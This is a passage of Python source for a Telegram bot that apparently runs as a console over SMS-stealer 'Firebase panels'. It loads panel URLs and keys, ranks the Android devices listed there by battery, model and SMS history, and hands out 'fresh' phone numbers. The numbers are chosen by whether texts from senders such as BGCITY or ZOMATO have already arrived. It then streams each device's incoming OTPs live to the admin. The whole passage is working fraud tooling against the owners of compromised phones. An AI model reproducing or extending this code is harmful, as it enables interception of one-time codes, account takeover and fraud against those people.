    kb.add(ib("🗑 Clear Claimed", "clear_claimed_confirm", "danger"), ib("🏠 Main Menu", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def dispense_fresh_number(chat_id: int, edit_msg_id: Optional[int] = None):
    if not STORE.get("panels") and not DEVS_FILE:
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("➕ Add Panel", "add_panel", "success"), ib("🏠 Main Menu", "main_menu", "primary"))
        safe_edit_or_send(chat_id, edit_msg_id, "❌ Pehle kam se kam ek Firebase Panel add karein.", reply_markup=kb)
        return

    if not STORE.get("multi_stream", True) and ACTIVE_STREAMS:
        for tid, sinfo in list(ACTIVE_STREAMS.items()):
            task = sinfo.get("task")
            if task and not task.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(task.cancel)

    candidate = None
    # 1. Instant <50ms pop from prewarmed buffer
    with DATA_LOCK:
        while PREWARMED_QUEUE:
            item = PREWARMED_QUEUE.pop(0)
            if item.get("phone") not in USED_NUMBERS:
                candidate = item
                break

    # 2. Live fallback if buffer temporarily empty
    if candidate is None and ENGINE_INSTANCE and ENGINE_LOOP:
        wait_msg = safe_send_message(chat_id, "⚡ <i>Buffer empty — fetching &amp; filtering live device...</i>", parse_mode="HTML")
        try:
            async def _grab_one():
                if not RANKED_DEVICES:
                    await ENGINE_INSTANCE.scan_and_rank_all_devices()
                for _ in range(3):
                    with DATA_LOCK:
                        if not RANKED_DEVICES:
                            break
                        batch = [RANKED_DEVICES.pop(0) for _ in range(min(12, len(RANKED_DEVICES)))]
                    res_list = await asyncio.gather(
                        *[ENGINE_INSTANCE.inspect_candidate_device(d, enforce_filters=True) for d in batch],
                        return_exceptions=True
                    )
                    for r in res_list:
                        if isinstance(r, tuple) and r[0] is not None:
                            return r[0]
                return None
            candidate = _run_async(_grab_one(), timeout=25)
        except Exception as e:
            logger.error(f"Fallback grab error: {e}")
        if wait_msg:
            try:
                bot.delete_message(chat_id, wait_msg.message_id)
            except Exception:
                pass

    if not candidate:
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("🎯 Filter Rules", "filter_menu", "primary"), ib("🔄 Re-Scan Now", "rescan_now", "success"))
        kb.add(ib("🏠 Main Menu", "main_menu", "primary"))
        safe_send_message(
            chat_id,
            "⚠️ <b>No matching fresh numbers ready right now.</b>\n"
            f"🎯 <b>Active Filters:</b> <i>{get_active_filters_summary()}</i>\n\n"
            "• Background scan refresh ho raha hai, ya apne filters check karein.",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    phone = candidate["phone"]
    cid = candidate["cid"]
    panel = candidate["panel"]
    last_ts = candidate.get("last_msg_ts", 0)
    sms_count = candidate.get("sms_count", 0)
    vitality = candidate.get("vitality", {"badge": "🟢 Online", "battery": "N/A", "model": "Android"})
    rel_time, exact_time = format_msg_time(last_ts)

    STATS["dispensed"] += 1
    claimed_entry = {
        "phone": phone,
        "cid": cid,
        "panel": panel,
        "panel_entry": candidate.get("panel_entry", panel),
        "sms_subpath": candidate.get("sms_subpath", "messages"),
        "claimed_at": time.time(),
        "vitality": vitality,
    }
    persist_claimed_entry(claimed_entry)
    tid = register_target(claimed_entry)

    flt_str = get_active_filters_summary()
    text = (
        "📱 <b>FRESH NUMBER ASSIGNED (INSTANT)</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📞 <b>Phone:</b> <code>{html.escape(phone)}</code> <i>(Tap to Copy)</i>\n"
        f"💓 <b>Device Health:</b> <code>{html.escape(vitality['badge'])}</code> (🔋 {html.escape(str(vitality.get('battery', 'N/A')))})\n"
        f"📱 <b>Device Model:</b> <code>{html.escape(str(vitality.get('model', 'Android')))}</code>\n"
        f"🕒 <b>Latest Activity:</b> <code>{exact_time} ({rel_time})</code>\n"
        f"📊 <b>SMS History:</b> <code>{sms_count} messages</code> | ⚡ <b>Buffer Left:</b> <code>{len(PREWARMED_QUEUE)}</code>\n"
        f"🆔 <b>Device ID:</b> <code>{html.escape(cid)}</code>\n"
        f"🎯 <b>Filters Passed:</b> <i>{flt_str}</i>\n"
        f"🌐 <b>Panel:</b> <code>{html.escape(panel)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("⚡ Stream Live OTP", f"stream:{tid}", "success"),
        ib("📩 Fetch Latest 5 Msg", f"fetch:{tid}", "primary")
    )
    kb.add(
        ib("💓 Check Live Status", f"check:{tid}", "primary"),
        ib("📋 Claimed Pool", "menu_claimed", "primary")
    )
    kb.add(
        ib("🔄 Next Fresh Number", "extract_fresh", "success"),
        ib("🏠 Main Menu", "main_menu", "primary")
    )
    safe_send_message(chat_id, text, parse_mode="HTML", reply_markup=kb)


def clear_prewarm_buffer():
    with DATA_LOCK:
        PREWARMED_QUEUE.clear()


# ─── ADMIN GATE ──────────────────────────────────────────────────────────────
def check_admin_access(message_or_call) -> bool:
    uid = message_or_call.from_user.id
    if uid != ADMIN_USER_ID:
        chat_id = message_or_call.chat.id if hasattr(message_or_call, "chat") else message_or_call.message.chat.id
        if hasattr(message_or_call, "id") and hasattr(message_or_call, "data"):
            try:
                bot.answer_callback_query(message_or_call.id, "⛔ Access Denied! Admin only.", show_alert=True)
            except Exception:
                pass
        safe_send_message(chat_id, f"⛔ <b>Access Denied!</b> Admin (<code>{ADMIN_USER_ID}</code>) only.", parse_mode="HTML")
        return False
    return True


# ─── TELEGRAM HANDLERS ───────────────────────────────────────────────────────
@bot.message_handler(commands=["start", "menu", "help"])
def start_command(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    STORE["last_chat_id"] = chat_id
    save_store()
    pop_state(message.from_user.id)

    bot.send_message(
        chat_id,
        "⚡ <b>Fresh Number &amp; OTP Pro V4 Ready!</b>",
        parse_mode="HTML",
        reply_markup=get_reply_keyboard()
    )
    send_or_edit_main_menu(chat_id)


@bot.message_handler(commands=["extract", "rank", "rescan", "stop", "bigbon", "claimed", "filters", "panels"])
def quick_commands(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    cmd = (message.text or "").split()[0].lower()
    if cmd == "/extract":
        dispense_fresh_number(chat_id)
    elif cmd == "/claimed":
        send_claimed_menu(chat_id)
    elif cmd == "/filters":
        send_filter_menu_message(chat_id)
    elif cmd == "/panels":
        send_panels_list_message(chat_id)
    elif cmd == "/bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        clear_prewarm_buffer()
        send_filter_menu_message(chat_id)
    elif cmd == "/rescan":
        safe_send_message(chat_id, "🔄 <b>Re-scanning all panels...</b>", parse_mode="HTML")
        clear_prewarm_buffer()
        if ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices(notify_chat=chat_id))
    elif cmd == "/stop":
        stopped = 0
        for sinfo in list(ACTIVE_STREAMS.values()):
            task = sinfo.get("task")
            if task and not task.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(task.cancel)
                stopped += 1
        ACTIVE_STREAMS.clear()
        safe_send_message(chat_id, f"⏹ <b>Stopped {stopped} stream(s).</b>", parse_mode="HTML", reply_markup=get_main_menu_keyboard())
    elif cmd == "/rank":
        _send_live_rank_report(chat_id)


def _send_live_rank_report(chat_id: int, message_id: Optional[int] = None):
    if not RANKED_DEVICES and ENGINE_INSTANCE:
        safe_send_message(chat_id, "🔍 <b>Ranking devices... Please wait.</b>", parse_mode="HTML")
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=35)
        except Exception:
            pass

    if not RANKED_DEVICES:
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("🔄 Re-Scan Now", "rescan_now", "success"), ib("🏠 Main Menu", "main_menu", "primary"))
        safe_edit_or_send(chat_id, message_id, "⚠️ <b>No active ranked devices found.</b>", reply_markup=kb)
        return

    with DATA_LOCK:
        top_pool = list(PREWARMED_QUEUE[:10])
    # Supplement from RANKED_DEVICES if prewarmed < 10
    lines = [
        "🏆 <b>TOP 10 ACTIVE NUMBERS (FILTERED &amp; RANKED)</b>",
        f"🎯 <i>Filters: {get_active_filters_summary()}</i>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    if top_pool:
        for i, dev in enumerate(top_pool, 1):
            rel, exact = format_msg_time(dev.get("last_msg_ts", 0))
            badge = dev.get("vitality", {}).get("badge", "🟢 Online")
            lines.append(f"<b>{i}.</b> <code>{dev['phone']}</code> — {badge}\n   🕒 Last SMS: <code>{exact} ({rel})</code>")
    else:
        with DATA_LOCK:
            sample = list(RANKED_DEVICES[:10])
        for i, dev in enumerate(sample, 1):
            rel, exact = format_msg_time(dev.get("last_msg_ts", 0))
            p_lbl = dev.get("phone") or f"CID:{dev['cid'][:12]}"
            lines.append(f"<b>{i}.</b> <code>{html.escape(p_lbl)}</code> — 🕒 <code>{exact} ({rel})</code>")

    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("⚡ Extract Top Number", "extract_fresh", "success"), ib("🔄 Refresh Rank", "live_rank", "primary"))
    kb.add(ib("🎯 Filter Rules", "filter_menu", "primary"), ib("🏠 Main Menu", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


@bot.message_handler(content_types=["document"])
def handle_document_upload(message):
    if not check_admin_access(message):
        return
    chat_id = message.chat.id
    user_id = message.from_user.id
    doc = message.document
    file_name = doc.file_name or "panels.txt"
    status_msg = safe_send_message(
        chat_id,
        f"📥 <b>Reading file:</b> <code>{html.escape(file_name)}</code>\n<i>Extracting Firebase panels...</i>",
        parse_mode="HTML"
    )
    try:
        file_info = bot.get_file(doc.file_id)
        raw_bytes = bot.download_file(file_info.file_path)
        try:
            content = raw_bytes.decode("utf-8")
        except UnicodeDecodeError:
            content = raw_bytes.decode("latin-1", errors="ignore")

        added, dupes, total = _add_panels_from_text(content)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            clear_prewarm_buffer()
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())

        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Extract Number", "extract_fresh", "success"), ib("📂 View Panels", "view_panels", "primary"))
        kb.add(ib("➕ Add More", "add_panel", "primary"), ib("🏠 Main Menu", "main_menu", "primary"))
        mid = status_msg.message_id if status_msg else None

        if total == 0:
            safe_edit_or_send(
                chat_id, mid,
                f"❌ <b>No valid Firebase URLs found in</b> <code>{html.escape(file_name)}</code>\n"
                "Supported: <code>.firebaseio.com</code>, <code>.firebasedatabase.app</code>, <code>url|||auth_key</code>, <code>?s=base64</code>.",
                reply_markup=kb
            )
        else:
            safe_edit_or_send(
                chat_id, mid,
                f"🎉 <b>Firebase Panels Loaded!</b>\n\n"
                f"📁 <b>File:</b> <code>{html.escape(file_name)}</code>\n"
                f"🔍 <b>Found:</b> <code>{total}</code> | ✅ <b>Added:</b> <code>{added}</code> | ⚠️ <b>Dupes:</b> <code>{dupes}</code>\n"
                f"📂 <b>Total Panels:</b> <code>{len(STORE['panels'])}</code>\n\n"
                "⚡ <i>Auto-scan triggered in background!</i>",
                reply_markup=kb
            )
    except Exception as e:
        mid = status_msg.message_id if status_msg else None
        safe_edit_or_send(chat_id, mid, f"❌ File read error: <code>{html.escape(str(e))}</code>")


@bot.message_handler(func=lambda m: True)
def handle_text(message):
    if not check_admin_access(message):
        return
    global CURRENT_CHAT_ID
    user_id = message.from_user.id
    chat_id = message.chat.id
    CURRENT_CHAT_ID = chat_id
    raw_text = (message.text or "").strip()
    low = raw_text.lower()

    # Navigation shortcuts
    if low in ("🏠 main menu", "main menu", "menu", "back", "wapas", "cancel", "home"):
        pop_state(user_id)
        send_or_edit_main_menu(chat_id)
        return

    # Persistent ReplyKeyboard buttons
    if raw_text.startswith("⚡ Extract Number") or raw_text.startswith("⚡ Extract Fresh Number"):
        pop_state(user_id)
        dispense_fresh_number(chat_id)
        return
    if raw_text == "📡 Live Radar":
        pop_state(user_id)
        send_live_radar_message(chat_id)
        return
    if raw_text == "🎯 Filter Rules":
        pop_state(user_id)
        send_filter_menu_message(chat_id)
        return
    if raw_text in ("📋 Claimed Pool", "📋 My Claimed Numbers"):
        pop_state(user_id)
        send_claimed_menu(chat_id)
        return
    if raw_text in ("➕ Add Panels", "➕ Add Panel"):
        set_state(user_id, step="add_panel")
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("🔙 Cancel / Main Menu", "main_menu", "primary"))
        safe_send_message(
            chat_id,
            "📝 <b>Add Firebase Panels:</b>\n\n"
            "• Firebase URLs paste karein (ya <code>url|||auth_key</code>, <code>?s=base64</code>)\n"
            "• Ya direct <b>.txt / .json file</b> upload karein!",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    # State machine for Filter Wizard
    st = get_state(user_id)
    step = st.get("step")

    if step == "filter_sender":
        # Support quick 1-line "SENDER | MESSAGE" format
        if "|" in raw_text:
            s_part, m_part = raw_text.split("|", 1)
            sender_val = "*" if s_part.strip().lower() in ("", "*", "any", "all") else s_part.strip()
            msg_val = "*" if m_part.strip().lower() in ("", "*", "any", "all") else m_part.strip()
            set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
            _ask_filter_mode(chat_id, sender_val, msg_val)
            return

        sender_val = "*" if low in ("*", "any", "all") else raw_text
        set_state(user_id, step="filter_msg", sender=sender_val)
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            f"✅ <b>Sender Set:</b> <code>{html.escape(sender_val)}</code>\n\n"
            "💬 <b>Step 2/3 — Message Keyword / Pattern likhein:</b>\n"
            "• Example: <code>Reward Code</code> ya <code>OTP, verify</code> ya regex <code>re:\\b\\d{7}\\b</code>\n"
            "• Ya <b>*</b> (Any Message) dabaye:",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if step == "filter_msg":
        msg_val = "*" if low in ("*", "any", "all") else raw_text
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg=msg_val)
        _ask_filter_mode(chat_id, sender_val, msg_val)
        return

    # Direct Firebase URL detection
    if "firebaseio.com" in low or "firebasedatabase.app" in low or "?s=" in low:
        added, dupes, total = _add_panels_from_text(raw_text)
        pop_state(user_id)
        if added > 0 and ENGINE_INSTANCE:
            clear_prewarm_buffer()
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices())
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Extract Number", "extract_fresh", "success"), ib("📂 View Panels", "view_panels", "primary"))
        kb.add(ib("🏠 Main Menu", "main_menu", "primary"))
        safe_send_message(
            chat_id,
            f"✅ <b>Firebase Panels Processed!</b>\n"
            f"🔍 Found: <code>{total}</code> | ➕ Added: <code>{added}</code> | ⚠️ Dupes: <code>{dupes}</code>\n"
            f"📂 Total Panels: <code>{len(STORE['panels'])}</code>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    # Direct 10-digit phone lookup
    ph = clean_phone(raw_text)
    if ph and len(re.sub(r"\D", "", raw_text)) <= 13:
        target = None
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                target = _run_async(ENGINE_INSTANCE.lookup_phone_across_panels(ph), timeout=10)
            except Exception:
                pass
        if target:
            tid = register_target(target)
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
            kb.add(ib("💓 Live Health", f"check:{tid}", "primary"), ib("🏠 Main Menu", "main_menu", "primary"))
            safe_send_message(
                chat_id,
                f"📱 <b>NUMBER FOUND IN CACHE!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📞 <b>Phone:</b> <code>{ph}</code>\n"
                f"🆔 <b>Device:</b> <code>{html.escape(target['cid'])}</code>\n"
                f"🌐 <b>Panel:</b> <code>{html.escape(target['panel'])}</code>",
                parse_mode="HTML",
                reply_markup=kb
            )
        else:
            safe_send_message(
                chat_id,
                f"❌ Number <code>{ph}</code> abhi active rank/cache mein nahi mila. <b>🔄 Re-Scan Now</b> run karke check karein!",
                parse_mode="HTML",
                reply_markup=get_main_menu_keyboard()
            )
        return

    send_or_edit_main_menu(chat_id)


def _ask_filter_mode(chat_id: int, sender_val: str, msg_val: str):
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(ib("🚫 EXCLUDE Numbers Matching This (Virgin/Fresh Mode)", "save_rule:exclude", "danger"))
    kb.add(ib("✅ ONLY MATCH Numbers Having This SMS", "save_rule:only", "success"))
    kb.add(ib("❌ Cancel", "filter_menu", "primary"))
    safe_send_message(
        chat_id,
        "🎯 <b>Step 3/3 — Filter Action Select Karein:</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🏢 <b>Sender:</b> <code>{html.escape(sender_val)}</code>\n"
        f"💬 <b>Message:</b> <code>{html.escape(msg_val)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "• <b>🚫 EXCLUDE:</b> Jis number pe yeh SMS pehle se aaya hai, usko <b>skip/filter out</b> karega.\n"
        "• <b>✅ ONLY MATCH:</b> Sirf wahi number dega jinpe yeh Sender/Message aaya ho.",
        parse_mode="HTML",
        reply_markup=kb
    )


@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    if not check_admin_access(call):
        return
    global CURRENT_CHAT_ID
    user_id = call.from_user.id
    chat_id = call.message.chat.id
    msg_id = call.message.message_id
    data = call.data or ""
    CURRENT_CHAT_ID = chat_id

    if data == "noop":
        bot.answer_callback_query(call.id)
        return

    if data == "main_menu":
        bot.answer_callback_query(call.id)
        pop_state(user_id)
        send_or_edit_main_menu(chat_id, msg_id)
        return

    if data == "extract_fresh":
        bot.answer_callback_query(call.id, "⚡ Extracting...")
        dispense_fresh_number(chat_id)
        return

    if data == "live_radar":
        bot.answer_callback_query(call.id, "🔄 Radar Refreshed")
        send_live_radar_message(chat_id, msg_id)
        return

    if data == "live_rank":
        bot.answer_callback_query(call.id)
        _send_live_rank_report(chat_id, msg_id)
        return

    if data == "rescan_now":
        if IS_SCANNING:
            bot.answer_callback_query(call.id, "⏳ Scan already in progress!")
            return
        bot.answer_callback_query(call.id, "🔄 Re-scanning panels...")
        clear_prewarm_buffer()
        if ENGINE_INSTANCE:
            _fire_async(ENGINE_INSTANCE.scan_and_rank_all_devices(notify_chat=chat_id))
        send_live_radar_message(chat_id, msg_id)
        return

    # ── Filters Menu & Wizard ──
    if data == "filter_menu":
        bot.answer_callback_query(call.id)
        pop_state(user_id)
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "toggle_bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        clear_prewarm_buffer()
        bot.answer_callback_query(call.id, f"Bigbon Filter: {'ON' if STORE['bigbon_filter'] else 'OFF'}")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "add_filter_wizard":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="filter_sender")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Sender (*)", "filter_any_sender", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            "🏢 <b>Step 1/3 — Sender Name / ID likhein:</b>\n\n"
            "• Example: <code>BGCITY</code> ya <code>BIGBKT, ZOMATO</code>\n"
            "• Ya 1-line shortcut bhejein: <code>SENDER | MESSAGE</code>\n"
            "  <i>(e.g. <code>BGCITY | OTP</code>)</i>\n"
            "• Ya kisi bhi sender ke liye <b>*</b> (Any Sender) dabaye:",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data == "filter_any_sender":
        bot.answer_callback_query(call.id)
        set_state(user_id, step="filter_msg", sender="*")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            "✅ <b>Sender Set:</b> <code>* (Any Sender)</code>\n\n"
            "💬 <b>Step 2/3 — Message Keyword / Pattern likhein:</b>\n"
            "• Example: <code>Reward Code</code> ya <code>7-digit</code> ya <code>re:\\b\\d{7}\\b</code>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data == "filter_any_msg":
        bot.answer_callback_query(call.id)
        st = get_state(user_id)
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg="*")
        _ask_filter_mode(chat_id, sender_val, "*")
        return

    if data.startswith("save_rule:"):
        mode = data.split(":", 1)[1]
        st = pop_state(user_id) or {}
        sender_val = st.get("sender", "*")
        msg_val = st.get("msg", "*")
        if sender_val == "*" and msg_val == "*":
            bot.answer_callback_query(call.id, "⚠️ Both Sender and Message cannot be *!")
            return
        name = f"{sender_val if sender_val != '*' else 'ANY'} → {msg_val if msg_val != '*' else 'ANY'}"[:28]
        new_rule = {
            "id": f"r{int(time.time() * 1000) % 1000000}",
            "name": name,
            "sender": sender_val,
            "msg": msg_val,
            "mode": mode,
            "is_regex": False,
            "enabled": True,
        }
        with DATA_LOCK:
            STORE.setdefault("custom_filters", []).append(new_rule)
        save_store()
        clear_prewarm_buffer()
        bot.answer_callback_query(call.id, f"✅ Filter Saved ({mode.upper()})! Buffer refreshing...")
        send_filter_menu_message(chat_id)
        return

    if data.startswith("toggle_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            for r in STORE.get("custom_filters", []):
                if r.get("id") == rid:
                    r["enabled"] = not r.get("enabled", True)
                    break
        save_store()
        clear_prewarm_buffer()
        bot.answer_callback_query(call.id, "🔄 Rule toggled! Buffer refreshing...")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("del_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            STORE["custom_filters"] = [r for r in STORE.get("custom_filters", []) if r.get("id") != rid]
        save_store()
        clear_prewarm_buffer()
        bot.answer_callback_query(call.id, "🗑 Rule deleted!")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "test_filters_now":
        bot.answer_callback_query(call.id, "🔍 Testing sample batch against active filters...")
        if not ENGINE_INSTANCE or not ENGINE_LOOP:
            return
        async def _test_batch():
            if not RANKED_DEVICES:
                await ENGINE_INSTANCE.scan_and_rank_all_devices()
            with DATA_LOCK:
                sample = list(RANKED_DEVICES[:12])
            if not sample:
                return 0, 0, []
            res = await asyncio.gather(
                *[ENGINE_INSTANCE.inspect_candidate_device(d, enforce_filters=True) for d in sample],
                return_exceptions=True
            )
            passed, rejected = 0, 0
            reasons = {}
            for r in res:
                if not isinstance(r, tuple):
                    continue
                if r[0] is not None:
                    passed += 1
                else:
                    rejected += 1
                    reasons[r[1]] = reasons.get(r[1], 0) + 1
            return passed, rejected, list(reasons.items())[:5]
        try:
            passed, rejected, rlist = _run_async(_test_batch(), timeout=20)
            rtxt = "\n".join(f"• <code>{html.escape(k)}</code>: {v}" for k, v in rlist) if rlist else "<i>No rejections</i>"
            safe_send_message(
                chat_id,
                f"🔍 <b>FILTER TEST REPORT (Sample Batch)</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"✅ <b>Passed:</b> <code>{passed}</code> | ❌ <b>Rejected:</b> <code>{rejected}</code>\n\n"
                f"<b>Breakdown:</b>\n{rtxt}",
                parse_mode="HTML",
                reply_markup=get_main_menu_keyboard()
            )
        except Exception as e:
            safe_send_message(chat_id, f"❌ Filter test error: <code>{html.escape(str(e))}</code>", parse_mode="HTML")
        return

    # ── Claimed Numbers & Streams ──
    if data == "menu_claimed":
        bot.answer_callback_query(call.id)
        send_claimed_menu(chat_id, msg_id)
        return

    if data == "refresh_claimed":
        bot.answer_callback_query(call.id, "💓 Checking live vitality...")
        if ENGINE_INSTANCE and ENGINE_LOOP:
            async def _refresh():
                with DATA_LOCK:
                    items = list(CLAIMED_POOL[:15])
                async def _upd(c):
                    c["vitality"] = await ENGINE_INSTANCE.check_device_vitality(c.get("panel_entry") or c["panel"], c["cid"], c.get("sms_subpath"))
                await asyncio.gather(*[_upd(c) for c in items], return_exceptions=True)
            try:
                _run_async(_refresh(), timeout=20)
            except Exception:
                pass
        send_claimed_menu(chat_id, msg_id)
        return

    if data == "clear_claimed_confirm":
        with DATA_LOCK:
            CLAIMED_POOL.clear()
        conn = get_db_connection()
        if conn:
            try:
                with conn.cursor() as cur:
                    cur.execute("TRUNCATE TABLE fresh_claimed_pool;")
                conn.commit()
            except Exception:
                pass
            finally:
                conn.close()
        save_store()
        bot.answer_callback_query(call.id, "🗑 Claimed list cleared!")
        send_claimed_menu(chat_id, msg_id)
        return

    if data.startswith("manage:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        bot.answer_callback_query(call.id)
        v = target.get("vitality", {"badge": "🟢 Active", "battery": "N/A", "model": "Android"})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
        kb.add(ib("💓 Re-Check Status", f"check:{tid}", "primary"), ib("📋 Claimed Pool", "menu_claimed", "primary"))
        kb.add(ib("🏠 Main Menu", "main_menu", "primary"))
        safe_edit_or_send(
            chat_id, msg_id,
            f"📱 <b>NUMBER MANAGEMENT</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📞 <b>Phone:</b> <code>{html.escape(target['phone'])}</code>\n"
            f"💓 <b>Live Status:</b> <code>{html.escape(v['badge'])}</code>\n"
            f"🔋 <b>Battery:</b> <code>{html.escape(str(v.get('battery', 'N/A')))}</code> | 📱 <code>{html.escape(str(v.get('model', 'Android')))}</code>\n"
            f"🌐 <b>Panel:</b> <code>{html.escape(target['panel'])}</code>",
            reply_markup=kb
        )
        return

    if data.startswith("check:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        bot.answer_callback_query(call.id, "💓 Checking live status...")
        v = target.get("vitality", {"badge": "N/A", "battery": "N/A", "model": "Android", "last_ts": 0})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        rel_str, exact_str = format_msg_time(v.get("last_ts", 0))
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
        kb.add(ib("🔄 Next Fresh Number", "extract_fresh", "success"), ib("📋 Claimed Pool", "menu_claimed", "primary"))
        safe_send_message(
            chat_id,
            f"💓 <b>LIVE VITALITY STATUS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📞 <b>Phone:</b> <code>{html.escape(target['phone'])}</code>\n"
            f"📡 <b>Status:</b> <code>{html.escape(v['badge'])}</code>\n"
            f"🔋 <b>Battery:</b> <code>{html.escape(str(v.get('battery', 'N/A')))}</code> | 📱 <code>{html.escape(str(v.get('model', 'Android')))}</code>\n"
            f"🕒 <b>Last SMS:</b> <code>{exact_str} ({rel_str})</code>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("stream:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target or not ENGINE_INSTANCE or not ENGINE_LOOP:
            bot.answer_callback_query(call.id, "⚠️ Session expired")
            return
        if not STORE.get("multi_stream", True) and ACTIVE_STREAMS:
            for sinfo in list(ACTIVE_STREAMS.values()):
                t = sinfo.get("task")
                if t and not t.done():
                    ENGINE_LOOP.call_soon_threadsafe(t.cancel)
            ACTIVE_STREAMS.clear()
        if tid in ACTIVE_STREAMS:
            bot.answer_callback_query(call.id, "⚡ Stream already active for this number!")
            return

        fut = asyncio.run_coroutine_threadsafe(ENGINE_INSTANCE.stream_device_otps(target, tid, chat_id), ENGINE_LOOP)
        ACTIVE_STREAMS[tid] = {"task": fut, "target": target, "started_at": time.time(), "hits": 0}
        bot.answer_callback_query(call.id, f"🚀 Streaming +91{target['phone']}!")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"), ib("💓 Live Health", f"check:{tid}", "primary"))
        kb.add(ib("🔄 Next Fresh Number", "extract_fresh", "success"), ib("⏹ Stop This Stream", f"stop_one:{tid}", "danger"))
        safe_send_message(
            chat_id,
            f"🚀 <b>Listening Live for</b> <code>{html.escape(target['phone'])}</code>...\n"
            "Any incoming SMS / OTP will arrive here within 1 second!",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("stop_one:"):
        tid = data.split(":", 1)[1]
        sinfo = ACTIVE_STREAMS.pop(tid, None)
        if sinfo and sinfo.get("task") and ENGINE_LOOP:
